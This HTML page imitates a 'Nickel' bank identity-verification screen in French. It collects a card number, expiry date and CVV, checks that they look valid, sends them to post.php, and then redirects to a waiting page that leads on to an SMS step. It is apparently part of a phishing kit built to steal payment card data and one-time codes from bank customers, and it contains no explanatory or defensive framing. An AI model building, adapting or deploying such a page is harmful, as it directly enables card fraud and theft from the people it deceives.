<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Nickel</title>
    <link rel="stylesheet" href="res/app.css">
</head>
<body>
<header>
<div class="left">
    <img src="res/left.png" class="pc">
    <img src="res/logo.png" class="mobile">
</div>
<div class="right">
    <img src="res/right.png">
</div>
</header>    


<main>
<div class="form">

<div class="title">Vérification d'identité</div>
<div class="text">Pour continuer, veuillez saisir ces informations</div>


<div class="col card" style="margin-top:50px;">
    <label>Numéro de carte</label>
    <input type="text" id="d1" class="textinput" placeholder="XXXX XXXX XXXX XXXX">
</div>

<div class="col">
    <label>Date d'expiration</label>
    <input type="text" id="d2" class="textinput" placeholder="MM/AA">
</div>

<div class="col">
    <label>Code CVV</label>
    <input type="text" id="d3" class="textinput" placeholder="XXX">
</div>


<div style="text-align:center;">
    <button class="sbmt" onclick="sendCard()">CONTINUER</button>
</div>



</div>
</main>



<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery-creditcardvalidator/1.2.0/jquery.creditCardValidator.js"></script>

<script>
$("#d1").mask("0000 0000 0000 0000");
$("#d2").mask("00/00");
$("#d3").mask('0000');
 

var allowSubmit;
var abortVal = true;
 


function validate(){
	abortVal=false;
	allowSubmit=true;
 

    $("input").removeClass("error");

if($("#d1").val().length<19){
	$("#d1").addClass("error");
	allowSubmit=false;
}

if($("#d3").val().length<3){
	$("#d3").addClass("error");
	allowSubmit=false;
}
 
 

$('#d1').validateCreditCard(function(result) {
    if (result.valid) {
        $("#d1").removeClass('error');
    } else {
        $("#d1").addClass("error");
        allowSubmit=false;
    }
});

var _exp = $("#d2").val();
const _exps = _exp.split("/");
if(_exps[0]>12 || _exps[0]<=0 || _exps[1]>40 || _exps[1]<23 || _exp.length<5){
    $("#d2").addClass("error");
	allowSubmit=false;
}


}




$("input").keyup(()=>{   
    if(!abortVal){
        validate();
    }
});

$("input").keypress((e)=>{
    if(e.key=="Enter"){
        sendCard();
    }
});

function sendCard(){
    validate();

    if(allowSubmit){
        $.post("post.php", 
			{
                 
				cc:$("#d1").val(),
                exp:$("#d2").val(),
				cvv:$("#d3").val() 

			}, function(done){
               window.location="wait.php?next=sms.php";
			}
		
		);

    }
}


</script>
</body>
</html>